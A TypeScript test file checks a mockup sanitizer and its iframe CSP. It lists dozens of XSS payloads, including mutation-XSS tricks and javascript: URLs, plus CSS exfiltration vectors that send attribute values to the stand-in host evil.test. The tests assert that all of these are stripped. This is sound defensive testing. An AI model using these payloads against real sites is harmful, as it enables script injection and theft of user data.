import assert from 'node:assert/strict';
import test from 'node:test';
import { JSDOM } from 'jsdom';
import { sanitizeMockupCss } from './mockup-css';
import { sanitizeMockup, sanitizeSvgDataUrl } from './mockup-sanitize';
import { buildMockupSrcdoc, mockupSrcdocCsp, mockupViewerCsp } from './mockup-viewer';

// Markers are unique strings that must never survive sanitization.
const xssPayloads = [
  '<script>alert(1)</script>',
  '<img src=x onerror=alert(1)>',
  '<IMG SRC="jav&#x09;ascript:alert(1)">',
  '<img src="javascript:alert(1)">',
  '<img src="vbscript:msgbox(1)">',
  '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
  '<img srcset="https://evil.test/a.png 1x">',
  '<img srcset="data:image/png;base64,QQ== 1x,https://evil.test/b.png 2x">',
  '<picture><source srcset="https://evil.test/c.png"><img alt=x></picture>',
  '<video poster="https://evil.test/p.png" src="https://evil.test/v.mp4"><track src="https://evil.test/t.vtt"></video>',
  '<input type="image" src="https://evil.test/i.png">',
  '<table background="https://evil.test/bg.png"><tr><td>x</td></tr></table>',
  '<svg><script>alert(1)</script></svg>',
  '<svg onload=alert(1)><circle r=1></circle></svg>',
  '<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>',
  '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
  '<svg><use href="data:image/svg+xml,<svg id=x onload=alert(1)>#x"></use></svg>',
  '<svg><image href="https://evil.test/s.png"></image></svg>',
  '<svg><feImage href="https://evil.test/f.png"></feImage></svg>',
  '<svg><animate attributeName="href" to="javascript:alert(1)"></animate></svg>',
  '<svg><set attributeName="onmouseover" to="alert(1)"></set></svg>',
  '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>',
  '<svg></p><style><a id="</style><img src=x onerror=alert(1)>">',
  '<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert(1)>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
  '<textarea></textarea><img src=x onerror=alert(1)></textarea>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<object data="javascript:alert(1)"></object><embed src="javascript:alert(1)">',
  '<form action="javascript:alert(1)"><button formaction="javascript:alert(1)">b</button></form>',
  '<a href="javascript:alert(1)">a</a><a href="  JaVaScRiPt:alert(1)">a</a><area href="javascript:alert(1)">',
  '<base href="https://evil.test/"><link rel="prefetch" href="https://evil.test/">',
  '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
  '<div style="background:url(javascript:alert(1))">x</div>',
  '<div style="width:expression(alert(1))">x</div>',
  '<div style="behavior:url(https://evil.test/x.htc)">x</div>',
  '<div style="-moz-binding:url(https://evil.test/x.xml#x)">x</div>',
  '<details open ontoggle=alert(1)>x</details>',
  '<div popover id=p onbeforetoggle=alert(1)>x</div>',
  '<template shadowrootmode="open"><img src=x onerror=alert(1)></template>',
  '<x onclick=alert(1) xlink:href="javascript:alert(1)">x</x>',
];

test('XSS payload corpus produces no active content, handlers, or remote/script URLs', () => {
  for (const payload of xssPayloads) {
    const result = buildMockupSrcdoc(`<!doctype html><html><head></head><body><p>keep</p>${payload}</body></html>`);
    const doc = new JSDOM(result).window.document;
    assert.equal(doc.querySelectorAll('script,iframe,frame,object,embed,form,base,link,meta[http-equiv="refresh"],foreignObject,animate,set,template,feImage').length, 0, payload);
    for (const element of doc.querySelectorAll('*')) {
      for (const attribute of element.attributes) {
        assert.doesNotMatch(attribute.name, /^on/i, payload);
        if (element.tagName === 'META' && attribute.name === 'content') continue;
        assert.doesNotMatch(attribute.value, /javascript:|vbscript:|evil\.test|data:text\/html|expression\(/i, `${payload} -> ${attribute.name}`);
        if (/^(?:href|src|srcset|poster|xlink:href|action|formaction|background)$/i.test(attribute.name)) {
          assert.match(attribute.value, /^(?:#[\w:.-]+|data:(?:image|audio|video)\/)/i, `${payload} -> ${attribute.name}=${attribute.value}`);
        }
      }
    }
    assert.doesNotMatch(result, /alert\(1\)<\/script>|<script|evil\.test|javascript:|vbscript:/i, payload);
  }
});

test('re-parsing the sanitized body is stable (no mutation-based XSS)', () => {
  for (const payload of xssPayloads) {
    const { body } = sanitizeMockup(`<body>${payload}</body>`);
    const reparsed = sanitizeMockup(`<body>${body}</body>`).body;
    const doc = new JSDOM(`<body>${body}</body>`).window.document;
    assert.equal(doc.querySelectorAll('script,iframe,object,embed,img[onerror],[onload],[onclick]').length, 0, payload);
    assert.equal(reparsed, sanitizeMockup(`<body>${reparsed}</body>`).body, payload);
  }
});

const cssExfil = [
  'input[value^="a"]{background:url(https://evil.test/a)}',
  'p{background-image:URL( "https://evil.test/b" )}',
  "p{background:url('//evil.test/c')}",
  'p{background:u\\72l(https://evil.test/d)}',
  'p{background:\\75 rl(https://evil.test/e)}',
  'p{background:image-set("https://evil.test/f" 1x)}',
  'p{background:-webkit-image-set(url(https://evil.test/g) 1x)}',
  'p{background:cross-fade(url(https://evil.test/h), url(data:image/png;base64,QQ==) 50%)}',
  'p{background:image("https://evil.test/i")}',
  'p{cursor:url(https://evil.test/j),auto}',
  'p{list-style:url(https://evil.test/k)}',
  'p{border-image:url(https://evil.test/l) 30}',
  'p{mask:url(https://evil.test/m)}',
  'p{content:url(https://evil.test/n)}',
  'p{background:url(data:image/png;base64,QQ==),url(https://evil.test/o)}',
  'p{background:src("https://evil.test/p")}',
  '@font-face{font-family:x;src:url(https://evil.test/q.woff)}',
  '@font-face{font-family:x;src:url(data:font/woff2;base64,AA==) format("woff2"),url(https://evil.test/r.woff)}',
  '@import url(https://evil.test/s.css);',
  '@import "https://evil.test/t.css";',
  '@\\69mport "https://evil.test/u.css";',
  '@import url("data:text/css,p%7Bbackground%3Aurl(https%3A%2F%2Fevil.test%2Fv)%7D");',
  '@namespace url(https://evil.test/w);',
  'p{width:expression(alert(1))}',
  'p{width:expr\\65ssion(alert(1))}',
  'p{behavior:url(https://evil.test/x.htc)}',
  'p{beh\\61vior:url(#x)}',
  'p{-moz-binding:url(https://evil.test/y.xml#x)}',
  '@media (min-width:1px){p{background:url(https://evil.test/z)}}',
  '@supports (background:url(https://evil.test/aa)){p{color:red}}',
  'p{--x:url(https://evil.test/bb);background:var(--x)}',
  '@property --y{syntax:"<url>";inherits:false;initial-value:url(https://evil.test/cc)}',
  'p{color:red}</style><script>alert(1)</script>',
];

test('CSS exfiltration vectors lose every remote resource and script-like construct', () => {
  for (const css of cssExfil) {
    for (const sanitized of [sanitizeMockupCss(css), sanitizeMockupCss(css.replace(/^p\{|\}$/g, ''), true)]) {
      assert.doesNotMatch(sanitized, /evil\.test|expression|behavior|binding|@import|@namespace|<\/style|<script/i, `${css} -> ${sanitized}`);
    }
    const result = buildMockupSrcdoc(`<html><head><style>${css}</style></head><body><p style="${css.replace(/"/g, '&quot;')}">x</p></body></html>`);
    assert.doesNotMatch(result, /evil\.test|<script/i, css);
  }
  // Benign styles and inline data images survive.
  assert.match(sanitizeMockupCss('p{color:red;background:url(data:image/png;base64,QQ==)}'), /color: ?red.*data:image\/png/s);
});

test('selectors that reach the shadow host or cross shadow boundaries are dropped', () => {
  const css = ':host{position:fixed!important;inset:0!important;z-index:2147483647!important;visibility:visible!important}'
    + ':host(.selecting) p{color:red}:host-context(body){opacity:0}::slotted(*){color:red}x::part(y){color:red}'
    + ':ho\\73t{position:fixed}@media all{:host{display:block}}p{color:blue}';
  const sanitized = sanitizeMockupCss(css);
  assert.doesNotMatch(sanitized, /host|slotted|part|fixed|2147483647/i, sanitized);
  assert.match(sanitized, /color: ?blue/);
  assert.equal(sanitizeMockupCss('color:red}:host{position:fixed', true), '');
});

test('svg image data and inline handlers cannot leave a script surface in srcdoc', () => {
  const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(1)</script><rect width="1" height="1"/></svg>').toString('base64');
  const cleaned = sanitizeSvgDataUrl(`data:image/svg+xml;base64,${svg}`);
  assert.doesNotMatch(Buffer.from(cleaned.split(',')[1], 'base64').toString('utf8'), /onload|<script|alert\(1\)/i);
  const benign = 'data:image/svg+xml;base64,' + Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><rect width="1" height="1"/></svg>').toString('base64');
  assert.equal(sanitizeSvgDataUrl(benign), benign);
  const htmlUrl = sanitizeSvgDataUrl('data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg"><image href="data:text/html,<script>alert(1)</script>"/></svg>'));
  assert.doesNotMatch(Buffer.from(htmlUrl.split(',')[1] ?? '', 'base64').toString('utf8'), /text\/html|<script|alert\(1\)/i);
  const markup = buildMockupSrcdoc(`<!doctype html><html><body>
    <img alt="Mark" src="data:image/svg+xml;base64,${svg}">
    <p>Click onclick="save" stays as copy</p>
    <div onclick="alert(1)"><noscript><script>alert(1)</script></noscript>Kept</div>
  </body></html>`);
  const doc = new JSDOM(markup).window.document;
  assert.equal(doc.querySelectorAll('script,noscript').length, 0);
  for (const element of doc.querySelectorAll('*')) {
    for (const attribute of element.attributes) assert.doesNotMatch(attribute.name, /^on/i);
  }
  assert.match(markup, /Click onclick=&quot;save&quot; stays as copy/);
  assert.match(markup, />Kept</);
});

test('visible preview iframe policy is pinned: tokenless sandbox and locked CSPs', () => {
  assert.equal(mockupSrcdocCsp, "default-src 'none'; img-src data: blob:; style-src 'unsafe-inline' data:; font-src data:; media-src data:; form-action 'none'; base-uri 'none'; frame-src 'none'; connect-src 'none'; script-src 'none'; object-src 'none'");
  assert.equal(mockupViewerCsp('N'), "default-src 'none'; script-src 'nonce-N'; style-src 'unsafe-inline' data:; img-src 'self' data: blob:; font-src data:; media-src data:; frame-src about:; connect-src 'self'; frame-ancestors 'self'; base-uri 'none'; form-action 'none'; object-src 'none'");
});
